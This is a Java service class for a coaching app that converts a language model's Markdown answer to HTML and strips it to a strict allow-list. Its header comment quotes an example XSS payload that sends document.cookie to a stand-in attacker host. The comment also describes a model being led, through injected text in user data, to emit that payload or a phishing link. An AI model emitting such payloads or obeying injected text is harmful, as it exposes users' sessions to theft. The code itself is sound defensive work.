package app.koraei.service;

import org.commonmark.parser.Parser;
import org.commonmark.renderer.html.HtmlRenderer;
import org.owasp.html.HtmlPolicyBuilder;
import org.owasp.html.PolicyFactory;
import org.springframework.stereotype.Service;

/**
 * Turns the coach's Markdown answer into HTML that is safe to put on the page (spec §7.8).
 *
 * <p>This is the step most often missing from applications built on language models, and the
 * consequence is concrete: a model can be talked into emitting
 * {@code <img src=x onerror="fetch('https://attacker/'+document.cookie)">}, and the text it is
 * repeating may well have arrived inside the athlete's own data. Rendered as raw HTML, that runs
 * with the signed-in user's privileges.
 *
 * <p>Two steps, in this order:
 * <ol>
 *   <li>Markdown is converted to HTML <em>server-side</em>. Doing it in the browser would mean
 *       shipping the model's raw output to the client and trusting a JavaScript library with it.
 *   <li>The result passes an allow-list sanitizer. Anything not explicitly permitted — script
 *       tags, event handlers, styles, iframes — is removed, whatever the model produced.
 * </ol>
 *
 * <p>Links are deliberately <b>not</b> allowed: a coaching answer has no reason to contain one,
 * and a clickable link chosen by a model that can be influenced through the athlete's own notes is
 * a phishing vector. They survive as plain text.
 *
 * <p>The Content-Security-Policy remains the second line of defence, not the first.
 */
@Service
public class CoachReplyRenderer {

    /**
     * What the coach is allowed to emit: enough to write a readable answer, nothing that can act.
     */
    private static final PolicyFactory SAFE_HTML = new HtmlPolicyBuilder()
            .allowElements("p", "br", "em", "strong", "code", "pre", "blockquote",
                    "ul", "ol", "li", "h4", "h5", "h6", "table", "thead", "tbody", "tr", "th", "td")
            // No attributes at all: without them there is no href, no src, no onerror, no style.
            .toFactory();

    private final Parser markdownParser = Parser.builder().build();
    private final HtmlRenderer htmlRenderer = HtmlRenderer.builder().build();

    /**
     * Renders one reply.
     *
     * @param markdown the model's raw answer; treated as hostile input regardless of its source
     * @return HTML containing only permitted elements, safe for {@code th:utext}
     */
    /**
     * The same text with the markup taken back off, for putting one answer inside another prompt.
     *
     * <p>Used when a box is told what the other boxes have already advised today, so the five
     * sections read as one plan. The model has no use for the tags and paying for them is paying
     * for nothing; a static method because it is a string transformation and belongs to nothing.
     */
    public static String toPlainText(String html) {
        if (html == null) {
            return "";
        }
        return html.replaceAll("<[^>]+>", " ").replaceAll("\\s+", " ").strip();
    }

    public String toSafeHtml(String markdown) {
        if (markdown == null || markdown.isBlank()) {
            return "";
        }
        String html = htmlRenderer.render(markdownParser.parse(markdown));
        return SAFE_HTML.sanitize(html);
    }
}
